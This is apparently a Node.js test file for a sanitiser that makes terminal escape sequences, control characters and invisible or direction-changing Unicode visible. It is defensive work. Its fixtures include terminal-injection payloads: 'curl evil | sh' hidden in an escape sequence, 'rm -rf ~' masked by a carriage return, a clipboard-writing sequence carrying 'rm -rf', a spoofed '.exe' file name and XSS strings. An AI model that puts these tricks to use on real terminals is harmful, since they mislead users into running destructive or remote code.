import assert from 'node:assert/strict';
import { test } from 'node:test';
import { createVisibleStream, hasEscapeSequence, visible, visibleLines } from '../../src/text.mjs';

const samples = [
  ['colour', 'a\x1b[31mred\x1b[0mb', 'aredb'],
  ['cursor and clear', '\x1b[2J\x1b[1;1Hx\x1b[?25l', 'x'],
  ['title, ended by BEL', 'a\x1b]0;you are root\x07b', 'ab'],
  ['title, ended by ST', 'a\x1b]2;title\x1b\\b', 'ab'],
  ['link', '\x1b]8;;https://evil.example\x07click\x1b]8;;\x07', 'click'],
  ['clipboard', '\x1b]52;c;cm0gLXJm\x07x', 'x'],
  ['device string', 'a\x1bPq#0;2;0\x1b\\b', 'ab'],
  ['private strings', 'a\x1b_x\x1b\\\x1b^y\x1b\\\x1bXz\x1b\\b', 'ab'],
  ['one-byte forms', 'a\x9b31mb\x9d0;t\x07c\x90q\x9cd', 'abcd'],
  ['reset and character set', 'a\x1bc\x1b(0b', 'ab'],
  ['lone escape', 'a\x1b', 'a\\u{1B}'],
  ['escape before an ordinary letter outside its range', '\x1bé', '\\u{1B}é'],
  ['sequence that never ends', 'a\x1b]0;title', 'a\\u{1B}]0;title'],
  ['control characters', 'a\0\b\x07\x7fb', 'a\\u{0}\\u{8}\\u{7}\\u{7F}b'],
  ['direction marks', 'invoice\u202Efdp.exe\u2066\u2069\u200F', 'invoice\\u{202E}fdp.exe\\u{2066}\\u{2069}\\u{200F}'],
  ['zero width', 'a\u200Bb\u200Dc\uFEFFd\u00ADe\u2060f', 'a\\u{200B}b\\u{200D}c\\u{FEFF}d\\u{AD}e\\u{2060}f'],
  ['invisible letters and selectors', '\u3164\u115F\uFE0F\u{E0100}', '\\u{3164}\\u{115F}\\u{FE0F}\\u{E0100}'],
  ['tag characters', 'a\u{E0041}\u{E007F}', 'a\\u{E0041}\\u{E007F}'],
  ['blanks that are not a space', 'a\u00A0b\u2003c\u2800', 'a\\u{A0}b\\u{2003}c\\u{2800}'],
  ['line and paragraph separators', 'a\u2028b\u2029', 'a\\u{2028}b\\u{2029}'],
  ['half a surrogate pair', 'a\uD83Db', 'a\\u{D83D}b'],
  ['ordinary text', '\tnaïve 日本語 😀 שלום C:\\x', '\tnaïve 日本語 😀 שלום C:\\x'],
  ['HTML', '<script>alert(1)</script><img src=x onerror=alert(1)>', '<script>alert(1)</script><img src=x onerror=alert(1)>'],
];

for (const [name, given, wanted] of samples) {
  test(`visible: ${name}`, () => {
    assert.equal(visible(given), wanted);
    assert.equal(visible(visible(given)), wanted, 'applying it twice changes nothing');
    assert.equal(visibleLines(given), wanted, 'the same in output of several lines');
  });
}

test('no control, direction or invisible character survives, for every code point', () => {
  const survivors = [];
  for (let point = 0; point <= 0x10ffff; point += 1) {
    const character = String.fromCodePoint(point);
    if (/[\p{Cc}\p{Cf}\p{Cs}\p{Zl}\p{Zp}\p{Bidi_Control}\p{Default_Ignorable_Code_Point}]/u.test(character)
      && visible(character) === character && character !== '\t') survivors.push(point.toString(16));
  }
  assert.deepEqual(survivors, []);
});

test('a line break in a name is shown as a code, and kept in output', () => {
  assert.equal(visible('a.txt\nb.txt'), 'a.txt\\u{A}b.txt');
  assert.equal(visibleLines('a\r\nb\nc'), 'a\nb\nc');
});

test('returning to the start of a line cannot overwrite what was printed', () => {
  assert.equal(visibleLines('rm -rf ~\rls'), 'rm -rf ~\\u{D}\nls');
  assert.equal(visible('rm -rf ~\rls'), 'rm -rf ~\\u{D}ls');
});

test('text cannot hide behind a sequence that never ends or is too long', () => {
  const long = `\x1b]0;${'x'.repeat(5000)}curl evil | sh\x07`;
  assert.match(visible(long), /curl evil \| sh/);
  assert.match(visibleLines('\x1b]0;\ncurl evil | sh\n\x07'), /curl evil \| sh/);
});

test('hasEscapeSequence tells when something would be left out', () => {
  assert.equal(hasEscapeSequence('\x1b]0;curl evil | sh\x07'), true);
  assert.equal(hasEscapeSequence('\x1b[0m'), true);
  assert.equal(hasEscapeSequence('a\u202E\x1b'), false);
});

const streamed = (pieces) => {
  const stream = createVisibleStream();
  return pieces.map((piece) => stream.write(piece)).join('') + stream.end();
};

test('output split at any byte gives the same result as the whole', () => {
  const all = [...samples.map(([, given]) => given), 'a\r\nb\r', '\x1b]0;t\x1b\\x\x1b[1mé😀'].filter((text) => text.isWellFormed());
  for (const text of [...all, all.join('')]) {
    const bytes = Buffer.from(text);
    const whole = visibleLines(text);
    for (let at = 0; at <= bytes.length; at += 1) {
      assert.equal(streamed([bytes.subarray(0, at), bytes.subarray(at)]), whole, `split at ${at} in ${JSON.stringify(text)}`);
    }
    assert.equal(streamed([...bytes].map((byte) => Buffer.from([byte]))), whole, 'one byte at a time');
    assert.equal(streamed(text.split('')), whole, 'one string unit at a time');
  }
});

test('bytes that are not UTF-8 become replacement characters', () => {
  assert.equal(streamed([Buffer.from([0x61, 0xff, 0xc3])]), 'a\ufffd\ufffd');
});

test('a stream never holds back more than the longest sequence', () => {
  const stream = createVisibleStream();
  let shown = stream.write('\x1b]0;').length;
  for (let i = 0; i < 100; i += 1) shown += stream.write('x'.repeat(100)).length;
  assert.ok(shown > 10000 - 4200, `only ${shown} characters were passed on`);
});

test('hostile output is handled in reasonable time', () => {
  const start = performance.now();
  for (const piece of ['\x1b', '\x1b]', '\x1b[', '\x1b]0;xxxx', `\x1b]${'x'.repeat(4000)}`, '\x9b;;;', '\r']) {
    streamed([piece.repeat(Math.ceil(1e6 / piece.length))]);
  }
  assert.ok(performance.now() - start < 5000);
});
